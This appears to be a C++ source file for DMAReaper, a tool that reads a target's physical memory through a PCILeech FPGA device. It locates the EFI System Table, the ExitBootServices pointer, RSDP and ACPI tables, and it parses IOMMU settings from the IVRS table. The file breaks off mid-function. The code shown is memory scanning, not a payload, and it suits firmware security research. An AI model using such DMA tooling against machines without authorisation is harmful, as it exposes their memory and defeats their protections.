/**
 * @file DMAReaper.cpp
 * @brief DMAReaper Implementation
 *
 * C++ port of DMAReaper.py by Pierre-Nicolas Allard-Coutu
 * For use with PCILeech firmware via compatible FPGA device
 */

#include "DMAReaper.h"
#include <cstdio>
#include <cstdarg>
#include <cstring>
#include <stdexcept>

//-----------------------------------------------------------------------------
// Constructor / Destructor
//-----------------------------------------------------------------------------

DMAReaper::DMAReaper() {
}

DMAReaper::~DMAReaper() {
    Close();
}

//-----------------------------------------------------------------------------
// Initialization
//-----------------------------------------------------------------------------

bool DMAReaper::Initialize(const char* device, const char* remote) {
    LC_CONFIG config = { 0 };
    config.dwVersion = LC_CONFIG_VERSION;
    config.dwPrintfVerbosity = m_config.verbose ? LC_CONFIG_PRINTF_V : 0;

    // Check if device string itself contains a remote prefix
    bool isRemoteDevice = (strncmp(device, "rpc://", 6) == 0) ||
                          (strncmp(device, "rawudp://", 9) == 0);

    if (remote && remote[0] != '\0') {
        // Remote mode: use szRemote field
        // When using remote, device should be "existing" to use whatever device
        // the remote agent has, or "fpga" for remote FPGA
        strncpy_s(config.szRemote, remote, MAX_PATH - 1);
        strncpy_s(config.szDevice, device, MAX_PATH - 1);
        Print("[*] Connecting to remote: %s (device: %s)\n", remote, device);
    } else if (isRemoteDevice) {
        // Device string contains remote address (e.g., "rpc://ip" or "rawudp://ip")
        strncpy_s(config.szDevice, device, MAX_PATH - 1);
        Print("[*] Connecting to: %s\n", device);
    } else {
        // Local device
        strncpy_s(config.szDevice, device, MAX_PATH - 1);
        Print("[*] Initializing local device: %s\n", device);
    }

    // Use LcCreateEx to get detailed error information
    PLC_CONFIG_ERRORINFO pErrorInfo = nullptr;
    m_hLC = LcCreateEx(&config, &pErrorInfo);

    if (!m_hLC) {
        Print("[-] Unable to initialize LeechCore\n");
        Print("[-] Device: %s\n", config.szDevice);
        if (config.szRemote[0] != '\0') {
            Print("[-] Remote: %s\n", config.szRemote);
        }

        // Print detailed error info if available
        if (pErrorInfo) {
            if (pErrorInfo->cwszUserText > 0) {
                Print("[-] Error: %S\n", pErrorInfo->wszUserText);
            }
            if (pErrorInfo->fUserInputRequest) {
                Print("[!] User input required - check device connection\n");
            }
            LcMemFree(pErrorInfo);
        }

        Print("\n");
        Print("[!] Possible causes:\n");
        Print("    - FPGA device not connected or not powered on\n");
        Print("    - FPGA driver (FTD3XX) not installed\n");
        Print("    - Another program is using the FPGA device\n");
        Print("    - USB cable issue or wrong USB port\n");
        Print("    - Remote agent not running (if using rpc://)\n");
        Print("\n");
        Print("[!] Try these device strings:\n");
        Print("    -d fpga                    # Standard FPGA\n");
        Print("    -d \"fpga://algo=0\"         # FPGA with algo=0\n");
        Print("    -d FPGA                    # Uppercase\n");
        Print("    -d usb3380                 # USB3380 based device\n");
        Print("    -d ft601                   # FT601 based device\n");
        return false;
    }

    if (pErrorInfo) {
        LcMemFree(pErrorInfo);
    }

    Print("[+] LeechCore device initialized: %s\n", config.szDeviceName);
    if (config.fRemote) {
        Print("[+] Remote connection established\n");
    }
    return true;
}

void DMAReaper::Close() {
    if (m_hLC) {
        LcClose(m_hLC);
        m_hLC = nullptr;
    }
}

//-----------------------------------------------------------------------------
// Debug / Print helpers
//-----------------------------------------------------------------------------

void DMAReaper::Debug(const char* fmt, ...) {
    if (!m_config.verbose) return;

    va_list args;
    va_start(args, fmt);
    vprintf(fmt, args);
    va_end(args);
}

void DMAReaper::Print(const char* fmt, ...) {
    va_list args;
    va_start(args, fmt);
    vprintf(fmt, args);
    va_end(args);
}

void DMAReaper::Hexdump(const uint8_t* data, size_t size, uint64_t baseAddr) {
    for (size_t i = 0; i < size; i += 16) {
        printf("%016llX  ", baseAddr + i);

        // Hex bytes
        for (size_t j = 0; j < 16; j++) {
            if (i + j < size) {
                printf("%02X ", data[i + j]);
            } else {
                printf("   ");
            }
        }

        printf(" ");

        // ASCII
        for (size_t j = 0; j < 16 && i + j < size; j++) {
            uint8_t c = data[i + j];
            printf("%c", (c >= 32 && c < 127) ? c : '.');
        }

        printf("\n");
    }
}

//-----------------------------------------------------------------------------
// Memory Read Helpers
//-----------------------------------------------------------------------------

bool DMAReaper::ReadBytes(uint64_t addr, size_t size, uint8_t* buffer) {
    if (!m_hLC || !buffer) return false;

    if (!LcRead(m_hLC, addr, (DWORD)size, buffer)) {
        return false;
    }

    return true;
}

uint64_t DMAReaper::ReadU64(uint64_t addr) {
    uint64_t value = 0;
    if (!ReadBytes(addr, sizeof(value), (uint8_t*)&value)) {
        throw std::runtime_error("Failed to read U64 at address");
    }
    return value;
}

uint32_t DMAReaper::ReadU32(uint64_t addr) {
    uint32_t value = 0;
    if (!ReadBytes(addr, sizeof(value), (uint8_t*)&value)) {
        throw std::runtime_error("Failed to read U32 at address");
    }
    return value;
}

//-----------------------------------------------------------------------------
// EFI Table Parsing
//-----------------------------------------------------------------------------

bool DMAReaper::ExtractExitBootServices(const uint8_t* efiTableData, size_t size, uint64_t efiTableAddr) {
    if (size < 0x60) {
        Debug("[!] EFI Table too small to parse at 0x%016llX\n", efiTableAddr);
        return false;
    }

    uint32_t revision = *(uint32_t*)(efiTableData + 0x20);
    uint64_t bsPtr = *(uint64_t*)(efiTableData + 0x60);

    if (revision == 0 || bsPtr == 0 || bsPtr % 8 != 0) {
        Debug("[!] Invalid EFI Table revision (%u) or BootServices pointer (0x%016llX).\n",
              revision, bsPtr);
        return false;
    }

    Print("\n[+] EFI Table Revision: 0x%08X\n", revision);
    Print("[+] EFI_BOOT_SERVICES pointer: 0x%016llX\n", bsPtr);

    // Read BootServices structure
    uint8_t bsData[0x100];
    if (!ReadBytes(bsPtr, sizeof(bsData), bsData)) {
        Debug("[!] EFI_BOOT_SERVICES structure is empty or unreadable.\n");
        return false;
    }

    // Check if all zeros
    bool allZero = true;
    for (size_t i = 0; i < sizeof(bsData); i++) {
        if (bsData[i] != 0) {
            allZero = false;
            break;
        }
    }

    if (allZero) {
        Debug("[!] EFI_BOOT_SERVICES structure is empty.\n");
        return false;
    }

    uint64_t exitBootPtr = *(uint64_t*)(bsData + 0xE8);
    if (exitBootPtr == 0) {
        return false;
    }

    return true;
}

uint64_t DMAReaper::SearchForEfiTable(int maxAttempts) {
    Print("[*] Searching for EFI Base\n");

    m_seenCandidates.clear();

    for (uint64_t baseAddr = m_config.minAddr; baseAddr < m_config.maxAddr; baseAddr += PAGE_SIZE * BATCH_SIZE) {
        // Prepare scatter read addresses
        std::vector<uint64_t> batchAddrs;
        for (uint32_t i = 0; i < BATCH_SIZE; i++) {
            uint64_t addr = baseAddr + i * PAGE_SIZE;
            if (addr < m_config.maxAddr) {
                batchAddrs.push_back(addr);
            }
        }

        if (batchAddrs.empty()) break;

        uint64_t rangeEnd = batchAddrs.back() + PAGE_SIZE;
        Debug("[*] Scanning range: 0x%016llX - 0x%016llX\n", baseAddr, rangeEnd);

        for (int attempt = 0; attempt < maxAttempts; attempt++) {
            // Allocate scatter MEMs
            PPMEM_SCATTER ppMEMs = nullptr;
            if (!LcAllocScatter1((DWORD)batchAddrs.size(), &ppMEMs)) {
                continue;
            }

            // Set addresses
            for (size_t i = 0; i < batchAddrs.size(); i++) {
                ppMEMs[i]->qwA = batchAddrs[i];
            }

            // Perform scatter read
            LcReadScatter(m_hLC, (DWORD)batchAddrs.size(), ppMEMs);

            // Check results
            for (size_t i = 0; i < batchAddrs.size(); i++) {
                if (!ppMEMs[i]->f || ppMEMs[i]->cb < 0x60) {
                    continue;
                }

                uint64_t addr = ppMEMs[i]->qwA;
                uint8_t* data = ppMEMs[i]->pb;
                DWORD dataLen = ppMEMs[i]->cb;

                // Search for EFI signature in page
                for (DWORD offset = 0; offset + EFI_SIG_SIZE <= dataLen; offset++) {
                    if (memcmp(data + offset, EFI_SIG, EFI_SIG_SIZE) == 0) {
                        uint64_t absAddr = addr + offset;

                        // Skip if already seen
                        if (m_seenCandidates.count(absAddr) > 0) {
                            continue;
                        }
                        m_seenCandidates.insert(absAddr);

                        Print("\n[+] EFI System Table Candidate found at 0x%016llX\n\n", absAddr);

                        size_t dumpSize = (dataLen - offset >= 0x80) ? 0x80 : (dataLen - offset);
                        Hexdump(data + offset, dumpSize, absAddr);

                        // Validate
                        if (ExtractExitBootServices(data + offset, dataLen - offset, absAddr)) {
                            Print("[+] Valid EFI System Table\n");
                            LcMemFree(ppMEMs);
                            return absAddr;
                        } else {
                            Print("\n[!] False positive - continuing search...\n\n");
                        }
                    }
                }
            }

            LcMemFree(ppMEMs);
        }
    }

    Print("[!] EFI System Table not found in scanned memory.\n");
    return 0;
}

uint64_t DMAReaper::SearchForRsdpDirect(int maxAttempts) {
    Print("[*] Searching for RSDP directly in memory\n");

    m_seenCandidates.clear();

    for (uint64_t baseAddr = m_config.minAddr; baseAddr < m_config.maxAddr; baseAddr += PAGE_SIZE * BATCH_SIZE) {
        // Prepare scatter read addresses
        std::vector<uint64_t> batchAddrs;
        for (uint32_t i = 0; i < BATCH_SIZE; i++) {
            uint64_t addr = baseAddr + i * PAGE_SIZE;
            if (addr < m_config.maxAddr) {
                batchAddrs.push_back(addr);
            }
        }

        if (batchAddrs.empty()) break;

        uint64_t rangeEnd = batchAddrs.back() + PAGE_SIZE;
        Debug("[*] Scanning range: 0x%016llX - 0x%016llX\n", baseAddr, rangeEnd);

        for (int attempt = 0; attempt < maxAttempts; attempt++) {
            // Allocate scatter MEMs
            PPMEM_SCATTER ppMEMs = nullptr;
            if (!LcAllocScatter1((DWORD)batchAddrs.size(), &ppMEMs)) {
                continue;
            }

            // Set addresses
            for (size_t i = 0; i < batchAddrs.size(); i++) {
                ppMEMs[i]->qwA = batchAddrs[i];
            }

            // Perform scatter read
            LcReadScatter(m_hLC, (DWORD)batchAddrs.size(), ppMEMs);

            // Check results
            for (size_t i = 0; i < batchAddrs.size(); i++) {
                if (!ppMEMs[i]->f || ppMEMs[i]->cb < sizeof(ACPI_RSDP)) {
                    continue;
                }

                uint64_t addr = ppMEMs[i]->qwA;
                uint8_t* data = ppMEMs[i]->pb;
                DWORD dataLen = ppMEMs[i]->cb;

                // Search for RSDP signature in page
                // RSDP must be on 16-byte boundary
                for (DWORD offset = 0; offset + RSDP_SIG_SIZE <= dataLen; offset += 16) {
                    if (memcmp(data + offset, RSDP_SIG, RSDP_SIG_SIZE) == 0) {
                        uint64_t absAddr = addr + offset;

                        // Skip if already seen
                        if (m_seenCandidates.count(absAddr) > 0) {
                            continue;
                        }
                        m_seenCandidates.insert(absAddr);

                        Print("\n[+] RSDP Candidate found at 0x%016llX\n\n", absAddr);

                        size_t dumpSize = (dataLen - offset >= 0x40) ? 0x40 : (dataLen - offset);
                        Hexdump(data + offset, dumpSize, absAddr);

                        // Validate RSDP checksum
                        ACPI_RSDP* rsdp = (ACPI_RSDP*)(data + offset);
                        uint8_t sum = 0;
                        for (size_t j = 0; j < 20; j++) {  // First 20 bytes for ACPI 1.0 checksum
                            sum += ((uint8_t*)rsdp)[j];
                        }

                        if (sum == 0) {
                            Print("[+] Valid RSDP (checksum OK)\n");
                            Print("[+] RSDP Revision: %u\n", rsdp->Revision);
                            Print("[+] RSDT Address: 0x%08X\n", rsdp->RsdtAddress);
                            if (rsdp->Revision >= 2) {
                                Print("[+] XSDT Address: 0x%016llX\n", rsdp->XsdtAddress);
                            }
                            LcMemFree(ppMEMs);
                            return absAddr;
                        } else {
                            Print("\n[!] Invalid checksum (sum=0x%02X) - continuing search...\n\n", sum);
                        }
                    }
                }
            }

            LcMemFree(ppMEMs);
        }
    }

    Print("[!] RSDP not found in scanned memory.\n");
    return 0;
}

uint64_t DMAReaper::FindTableDirectly(const char* signature) {
    Print("[*] Searching for '%s' table directly in memory\n", signature);

    size_t sigLen = strlen(signature);
    if (sigLen != 4) {
        Print("[-] Invalid signature length (must be 4 characters)\n");
        return 0;
    }

    m_seenCandidates.clear();

    for (uint64_t baseAddr = m_config.minAddr; baseAddr < m_config.maxAddr; baseAddr += PAGE_SIZE * BATCH_SIZE) {
        // Prepare scatter read addresses
        std::vector<uint64_t> batchAddrs;
        for (uint32_t i = 0; i < BATCH_SIZE; i++) {
            uint64_t addr = baseAddr + i * PAGE_SIZE;
            if (addr < m_config.maxAddr) {
                batchAddrs.push_back(addr);
            }
        }

        if (batchAddrs.empty()) break;

        uint64_t rangeEnd = batchAddrs.back() + PAGE_SIZE;
        Debug("[*] Scanning range: 0x%016llX - 0x%016llX\n", baseAddr, rangeEnd);

        for (int attempt = 0; attempt < m_config.intensity; attempt++) {
            // Allocate scatter MEMs
            PPMEM_SCATTER ppMEMs = nullptr;
            if (!LcAllocScatter1((DWORD)batchAddrs.size(), &ppMEMs)) {
                continue;
            }

            // Set addresses
            for (size_t i = 0; i < batchAddrs.size(); i++) {
                ppMEMs[i]->qwA = batchAddrs[i];
            }

            // Perform scatter read
            LcReadScatter(m_hLC, (DWORD)batchAddrs.size(), ppMEMs);

            // Check results
            for (size_t i = 0; i < batchAddrs.size(); i++) {
                if (!ppMEMs[i]->f || ppMEMs[i]->cb < sizeof(ACPI_TABLE_HEADER)) {
                    continue;
                }

                uint64_t addr = ppMEMs[i]->qwA;
                uint8_t* data = ppMEMs[i]->pb;
                DWORD dataLen = ppMEMs[i]->cb;

                // Search for signature in page
                for (DWORD offset = 0; offset + 4 <= dataLen; offset++) {
                    if (memcmp(data + offset, signature, 4) == 0) {
                        uint64_t absAddr = addr + offset;

                        // Skip if already seen
                        if (m_seenCandidates.count(absAddr) > 0) {
                            continue;
                        }
                        m_seenCandidates.insert(absAddr);

                        // Validate it looks like an ACPI table
                        if (offset + sizeof(ACPI_TABLE_HEADER) <= dataLen) {
                            ACPI_TABLE_HEADER* hdr = (ACPI_TABLE_HEADER*)(data + offset);

                            // Sanity check: length should be reasonable
                            if (hdr->Length >= sizeof(ACPI_TABLE_HEADER) && hdr->Length < 0x10000) {
                                Print("\n[+] %s table candidate at 0x%016llX\n", signature, absAddr);
                                Print("[+] Length: %u bytes\n", hdr->Length);
                                Print("[+] Revision: %u\n", hdr->Revision);
                                Print("[+] OEM ID: %.6s\n", hdr->OEMID);
                                Print("[+] OEM Table ID: %.8s\n", hdr->OEMTableID);

                                // Calculate checksum
                                uint8_t sum = 0;
                                if (hdr->Length <= dataLen - offset) {
                                    for (uint32_t j = 0; j < hdr->Length; j++) {
                                        sum += data[offset + j];
                                    }
                                    if (sum == 0) {
                                        Print("[+] Checksum: Valid\n");

                                        if (m_config.verbose) {
                                            Print("\n[+] Table Hexdump:\n\n");
                                            size_t dumpSize = (hdr->Length < 256) ? hdr->Length : 256;
                                            Hexdump(data + offset, dumpSize, absAddr);
                                        }

                                        LcMemFree(ppMEMs);
                                        return absAddr;
                                    } else {
                                        Print("[!] Checksum: Invalid (sum=0x%02X)\n", sum);
                                    }
                                } else {
                                    Print("[!] Table extends beyond readable memory\n");
                                }
                            }
                        }
                    }
                }
            }

            LcMemFree(ppMEMs);
        }
    }

    Print("[!] %s table not found in scanned memory.\n", signature);
    return 0;
}

bool DMAReaper::ParseIvrsTable(uint64_t ivrsAddr) {
    Print("\n========== IVRS Table Analysis ==========\n\n");

    // Read IVRS header
    IVRS_HEADER ivrsHeader;
    if (!ReadBytes(ivrsAddr, sizeof(ivrsHeader), (uint8_t*)&ivrsHeader)) {
        Print("[-] Failed to read IVRS header\n");
        return false;
    }

    Print("[+] IVRS Table at: 0x%016llX\n", ivrsAddr);
    Print("[+] Length: %u bytes\n", ivrsHeader.Header.Length);
    Print("[+] Revision: %u\n", ivrsHeader.Header.Revision);
    Print("[+] OEM ID: %.6s\n", ivrsHeader.Header.OEMID);
    Print("[+] OEM Table ID: %.8s\n", ivrsHeader.Header.OEMTableID);
    Print("[+] Creator ID: %.4s\n", ivrsHeader.Header.CreatorID);

    // Parse IVinfo field
    Print("\n[+] IVinfo: 0x%08X\n", ivrsHeader.IVinfo);
    Print("    [0] EFRSup (Extended Feature Register):  %s\n", (ivrsHeader.IVinfo & 0x01) ? "Yes" : "No");
    Print("    [1] DMA Remap Support (PreBoot DMA):     %s\n", (ivrsHeader.IVinfo & 0x02) ? "Yes" : "No");
    Print("    [4] ATS Support:                          %s\n", (ivrsHeader.IVinfo & (1 << 4)) ? "Yes" : "No");
    Print("    [5] PPR Support (Page Request):           %s\n", (ivrsHeader.IVinfo & (1 << 5)) ? "Yes" : "No");
    Print("    [6] GT Support (Guest Translation):       %s\n", (ivrsHeader.IVinfo & (1 << 6)) ? "Yes" : "No");
    Print("    [7] GIoSup (Guest I/O Support):           %s\n", (ivrsHeader.IVinfo & (1 << 7)) ? "Yes" : "No");
    Print("    [8] IA Support (Interrupt Address):       %s\n", (ivrsHeader.IVinfo & (1 << 8)) ? "Yes" : "No");
    Print("    [13:9] PA (Physical Address) size:        %u bits\n", ((ivrsHeader.IVinfo >> 9) & 0x1F) + 1);
    Print("    [18:14] VA (Virtual Address) size:        %u bits\n", ((ivrsHeader.IVinfo >> 14) & 0x1F) + 1);
    Print("    [22:19] HtAtsResv:                         0x%X\n", (ivrsHeader.IVinfo >> 19) & 0xF);

    // Read entire table
    std::vector<uint8_t> tableData(ivrsHeader.Header.Length);
    if (!ReadBytes(ivrsAddr, ivrsHeader.Header.Length, tableData.data())) {
        Print("[-] Failed to read full IVRS table\n");
        return false;
    }

    // Parse blocks
    size_t offset = sizeof(IVRS_HEADER);
    int blockNum = 0;

    while (offset < ivrsHeader.Header.Length) {
        uint8_t blockType = tableData[offset];
        uint16_t blockLength = *(uint16_t*)(tableData.data() + offset + 2);

        blockNum++;
        Print("\n========== Block %d ==========\n", blockNum);
        Print("[+] Block Type: 0x%02X ", blockType);

        if (blockType == 0x10 || blockType == 0x11 || blockType == 0x40) {
            // IVHD Block
            const char* typeStr = (blockType == 0x10) ? "(Legacy)" :
                                 (blockType == 0x11) ? "(Standard)" : "(Extended)";
            Print("- IVHD %s\n", typeStr);
            Print("[+] Block Length: %u bytes\n", blockLength);

            if (offset + blockLength > ivrsHeader.Header.Length) {
                Print("[-] Block extends beyond table\n");
                break;
            }

            uint8_t flags = tableData[offset + 1];
            uint16_t deviceID = *(uint16_t*)(tableData.data() + offset + 4);
            uint16_t capOffset = *(uint16_t*)(tableData.data() + offset + 6);
            uint64_t baseAddress = *(uint64_t*)(tableData.data() + offset + 8);
            uint16_t pciSegment = *(uint16_t*)(tableData.data() + offset + 16);
            uint16_t iommuInfo = *(uint16_t*)(tableData.data() + offset + 18);

            Print("[+] Flags: 0x%02X\n", flags);
            Print("    [0] HtTunEn (HyperTransport Tunnel Enable): %s\n", (flags & 0x01) ? "Yes" : "No");
            Print("    [1] PassPW (Pass Posted Writes):            %s\n", (flags & 0x02) ? "Yes" : "No");
            Print("    [2] ResPassPW (Response Pass Posted Write): %s\n", (flags & 0x04) ? "Yes" : "No");
            Print("    [3] Isoc (Isochronous):                     %s\n", (flags & 0x08) ? "Yes" : "No");
            Print("    [4] IotlbSup (IOTLB Support):               %s\n", (flags & 0x10) ? "Yes" : "No");
            Print("    [5] Coherent:                                %s\n", (flags & 0x20) ? "Yes" : "No");
            Print("    [6] PreFSup (Prefetch Support):             %s\n", (flags & 0x40) ? "Yes" : "No");
            Print("    [7] PPRSup (Peripheral Page Request):        %s\n", (flags & 0x80) ? "Yes" : "No");

            Print("[+] Device ID (IOMMU): %04X (Bus:%02X Dev:%02X Func:%02X)\n",
                  deviceID, (deviceID >> 8) & 0xFF, (deviceID >> 3) & 0x1F, deviceID & 0x07);
            Print("[+] Capability Offset: 0x%04X\n", capOffset);
            Print("[+] IOMMU Base Address (MMIO): 0x%016llX\n", baseAddress);
            Print("[+] PCI Segment: %u\n", pciSegment);
            Print("[+] IOMMU Info: 0x%04X\n", iommuInfo);
            Print("    [4:0] UnitID: %u\n", iommuInfo & 0x1F);
            Print("    [7:5] Reserved: %u\n", (iommuInfo >> 5) & 0x07);
            Print("    [12:8] MSI Num: %u\n", (iommuInfo >> 8) & 0x1F);

            if (blockType == 0x11 || blockType == 0x40) {
                uint32_t iommuAttr = *(uint32_t*)(tableData.data() + offset + 20);
                Print("[+] IOMMU Attributes: 0x%08X\n", iommuAttr);
            }

            if (blockType == 0x11 && blockLength >= 40) {
                uint64_t efrImage = *(uint64_t*)(tableData.data() + offset + 24);
                Print("[+] EFR Register Image: 0x%016llX\n", efrImage);
            }

            // Parse device entries
            size_t devEntryOffset = (blockType == 0x10) ? 24 : (blockType == 0x11) ? 40 : 24;
            size_t devEntryEnd = blockLength;
            int devEntryNum = 0;

            Print("\n[+] Device Entries:\n");
            while (devEntryOffset < devEntryEnd) {
                uint8_t entryType = tableData[offset + devEntryOffset];

                if (entryType == 0) break; // Reserved/end

                devEntryNum++;
                uint8_t dataLen = 0;

                switch (entryType) {
                    case 1: // All
                        Print("    [%d] Type 0x01 - ALL devices\n", devEntryNum);
                        dataLen = 4;
                        break;
                    case 2: // Select
                    {
                        uint16_t devID = *(uint16_t*)(tableData.data() + offset + devEntryOffset + 1);
                        uint8_t flags = tableData[offset + devEntryOffset + 3];
                        Print("    [%d] Type 0x02 - SELECT Device: %04X (Bus:%02X Dev:%02X Func:%02X), Flags:0x%02X\n",
                              devEntryNum, devID, (devID >> 8) & 0xFF, (devID >> 3) & 0x1F, devID & 0x07, flags);
                        dataLen = 4;
                        break;
                    }
                    case 3: // Start Range
                    {
                        uint16_t devID = *(uint16_t*)(tableData.data() + offset + devEntryOffset + 1);
                        uint8_t flags = tableData[offset + devEntryOffset + 3];
                        Print("    [%d] Type 0x03 - START RANGE: %04X, Flags:0x%02X\n",
                              devEntryNum, devID, flags);
                        dataLen = 4;
                        break;
                    }
                    case 4: // End Range
                    {
                        uint16_t devID = *(uint16_t*)(tableData.data() + offset + devEntryOffset + 1);
                        Print("    [%d] Type 0x04 - END RANGE: %04X\n", devEntryNum, devID);
                        dataLen = 4;
                        break;
                    }
                    case 0x42: // Alias Select
                    case 0x43: // Alias Start Range
                    {
                        uint16_t devID = *(uint16_t*)(tableData.data() + offset + devEntryOffset + 1);
                        uint8_t flags = tableData[offset + devEntryOffset + 3];
                        uint16_t srcDevID = *(uint16_t*)(tableData.data() + offset + devEntryOffset + 4);
                        Print("    [%d] Type 0x%02X - ALIAS: Dev:%04X Src:%04X Flags:0x%02X\n",
                              devEntryNum, entryType, devID, srcDevID, flags);
                        dataLen = 8;
                        break;
                    }
                    case 0x46: // Extended Select
                    case 0x47: // Extended Start Range
                    {
                        uint16_t devID = *(uint16_t*)(tableData.data() + offset + devEntryOffset + 1);
                        uint8_t flags = tableData[offset + devEntryOffset + 3];
                        uint32_t extData = *(uint32_t*)(tableData.data() + offset + devEntryOffset + 4);
                        Print("    [%d] Type 0x%02X - EXTENDED: Dev:%04X Flags:0x%02X ExtData:0x%08X\n",
                              devEntryNum, entryType, devID, flags, extData);
                        dataLen = 8;
                        break;
                    }
                    case 0x48: // Special Device
                    {
                        uint16_t devID = *(uint16_t*)(tableData.data() + offset + devEntryOffset + 1);
                        uint8_t flags = tableData[offset + devEntryOffset + 3];
                        uint8_t handle = tableData[offset + devEntryOffset + 4];
                        uint16_t srcDevID = *(uint16_t*)(tableData.data() + offset + devEntryOffset + 5);
                        uint8_t variety = tableData[offset + devEntryOffset + 7];
                        Print("    [%d] Type 0x48 - SPECIAL: Dev:%04X Handle:%02X Src:%04X Var:%02X\n",
                              devEntryNum, devID, handle, srcDevID, variety);
                        dataLen = 8;
                        break;
                    }
                    default:
                        Print("    [%d] Type 0x%02X - Unknown entry type\n", devEntryNum, entryType);
                        dataLen = 4;
                        break;
                }

                devEntryOffset += dataLen;
                if (devEntryOffset > devEntryEnd) break;
            }

        } else if (blockType == 0x20 || blockType == 0x21 || blockType == 0x22) {
            // IVMD Block
            const char* typeStr = (blockType == 0x20) ? "(All)" :
                                 (blockType == 0x21) ? "(Specified)" : "(Range)";
            Print("- IVMD %s\n", typeStr);
            Print("[+] Block Length: %u bytes\n", blockLength);

            if (offset + blockLength > ivrsHeader.Header.Length) {
                Print("[-] Block extends beyond table\n");
                break;
            }

            uint8_t flags = tableData[offset + 1];
            uint16_t deviceID = *(uint16_t*)(tableData.data() + offset + 4);
            uint64_t startAddr = *(uint64_t*)(tableData.data() + offset + 16);
            uint64_t memLength = *(uint64_t*)(tableData.data() + offset + 24);

            Print("[+] Flags: 0x%02X\n", flags);
            Print("    [0] Unity:        %s\n", (flags & 0x01) ? "Yes" : "No");
            Print("    [1] Read:         %s\n", (flags & 0x02) ? "Yes" : "No");
            Print("    [2] Write:        %s\n", (flags & 0x04) ? "Yes" : "No");
            Print("    [3] ExclRange:    %s\n", (flags & 0x08) ? "Yes" : "No");

            if (blockType != 0x20) {
                Print("[+] Device ID: %04X (Bus:%02X Dev:%02X Func:%02X)\n",
                      deviceID, (deviceID >> 8) & 0xFF, (deviceID >> 3) & 0x1F, deviceID & 0x07);
            }
            Print("[+] Start Address: 0x%016llX\n", startAddr);
            Print("[+] Memory Length: 0x%016llX (%llu MB)\n", memLength, memLength / (1024*1024));
        } else {
            Print("- Unknown Block Type\n");
            Print("[+] Block Length: %u bytes\n", blockLength);
        }

        offset += blockLength;
    }

    Print("\n========================================\n");
    return true;
}

//-----------------------------------------------------------------------------
// ACPI Table Discovery
//-----------------------------------------------------------------------------

uint64_t DMAReaper::FindAcpiVendorTable(uint64_t efiSystemTableAddr) {
    try {
        uint64_t bootServicesPtr = ReadU64(efiSystemTableAddr + 0x60);
        uint64_t entries = ReadU64(efiSystemTableAddr + 0x68);
        uint64_t cfgTblPtr = ReadU64(efiSystemTableAddr + 0x70);

        Print("[+] BootServices pointer: 0x%016llX\n", bootServicesPtr);
        Print("[+] Config table entries: %llu\n", entries);
        Print("[+] Config table pointer: 0x%016llX\n", cfgTblPtr);

        // Verbose hexdump of configuration table
        if (m_config.verbose && entries > 0 && entries < 100) {
            size_t totalCfgSize = (size_t)(entries * 24);
            std::vector<uint8_t> cfgData(totalCfgSize);
            if (ReadBytes(cfgTblPtr, totalCfgSize, cfgData.data())) {
                Print("\n[+] Hexdump of Configuration Table (entries x 24 bytes = %zu bytes) at 0x%016llX:\n\n",
                      totalCfgSize, cfgTblPtr);
                Hexdump(cfgData.data(), totalCfgSize, cfgTblPtr);
            }
        }

        // Search for ACPI 2.0 GUID
        uint64_t cur = cfgTblPtr;
        for (uint64_t i = 0; i < entries; i++) {
            uint8_t guidBytes[16];
            if (!ReadBytes(cur, 16, guidBytes)) {
                cur += 24;
                continue;
            }

            if (memcmp(guidBytes, ACPI20_GUID, 16) == 0) {
                uint32_t vendorTablePtr32 = ReadU32(cur + 16);
                uint64_t vendorTablePtr = vendorTablePtr32;

                Print("[+] ACPI 2.0 GUID matched at entry %llu\n", i);
                Print("[+] VendorTable pointer: 0x%08X\n", vendorTablePtr32);

                if (m_config.verbose) {
                    // RSDP is typically 36 or 40 bytes
                    uint8_t rsdpData[40];
                    if (ReadBytes(vendorTablePtr, sizeof(rsdpData), rsdpData)) {
                        Print("\n[+] Hexdump of Vendor Table (RSDP) at 0x%08X:\n\n", vendorTablePtr32);
                        Hexdump(rsdpData, sizeof(rsdpData), vendorTablePtr);
                    }
                }

                return vendorTablePtr;
            }

            cur += 24;
        }

        Print("[-] ACPI 2.0 GUID not found in config table entries\n");
        return 0;

    } catch (const std::exception& e) {
        Print("[-] Error finding ACPI vendor table: %s\n", e.what());
        return 0;
    }
}

uint64_t DMAReaper::FindDmarFromRsdp(uint64_t rsdpAddr) {
    try {
        // Read RSDP structure properly
        ACPI_RSDP rsdp;
        if (!ReadBytes(rsdpAddr, sizeof(rsdp), (uint8_t*)&rsdp)) {
            Print("[-] Failed to read RSDP at 0x%016llX\n", rsdpAddr);
            return 0;
        }

        Print("[+] RSDP at: 0x%016llX\n", rsdpAddr);
        Print("[+] RSDP Revision: %u\n", rsdp.Revision);
        Print("[+] RSDT Address (32-bit): 0x%08X\n", rsdp.RsdtAddress);

        uint64_t sdtAddr = 0;
        bool useXsdt = false;
        int entrySize = 4;  // 32-bit for RSDT, 64-bit for XSDT

        // For ACPI 2.0+ (Revision >= 2), prefer XSDT (64-bit addresses)
        if (rsdp.Revision >= 2 && rsdp.XsdtAddress != 0) {
            Print("[+] XSDT Address (64-bit): 0x%016llX\n", rsdp.XsdtAddress);
            sdtAddr = rsdp.XsdtAddress;
            useXsdt = true;
            entrySize = 8;
        } else {
            sdtAddr = rsdp.RsdtAddress;
        }

        if (sdtAddr == 0 || sdtAddr == 0xFFFFFFFF || sdtAddr == 0xFFFFFFFFFFFFFFFFULL) {
            Print("[-] Invalid SDT address\n");
            return 0;
        }

        // Read SDT header
        ACPI_TABLE_HEADER sdtHeader;
        if (!ReadBytes(sdtAddr, sizeof(sdtHeader), (uint8_t*)&sdtHeader)) {
            Print("[-] Failed to read %s header at 0x%016llX\n", useXsdt ? "XSDT" : "RSDT", sdtAddr);
            return 0;
        }

        Print("[+] %s at: 0x%016llX, Length: %u\n", useXsdt ? "XSDT" : "RSDT", sdtAddr, sdtHeader.Length);

        if (m_config.verbose) {
            size_t dumpLen = (sdtHeader.Length < 512) ? sdtHeader.Length : 512;
            std::vector<uint8_t> sdtData(dumpLen);
            if (ReadBytes(sdtAddr, dumpLen, sdtData.data())) {
                Print("\n[+] Hexdump of %s:\n\n", useXsdt ? "XSDT" : "RSDT");
                Hexdump(sdtData.data(), dumpLen, sdtAddr);
            }
        }

        if (sdtHeader.Length < sizeof(ACPI_TABLE_HEADER) + entrySize) {
            Print("[-] %s length too small: %u\n", useXsdt ? "XSDT" : "RSDT", sdtHeader.Length);
            return 0;
        }

        // Calculate number of entries
        uint32_t entryCount = (sdtHeader.Length - sizeof(ACPI_TABLE_HEADER)) / entrySize;
        uint64_t entryBase = sdtAddr + sizeof(ACPI_TABLE_HEADER);

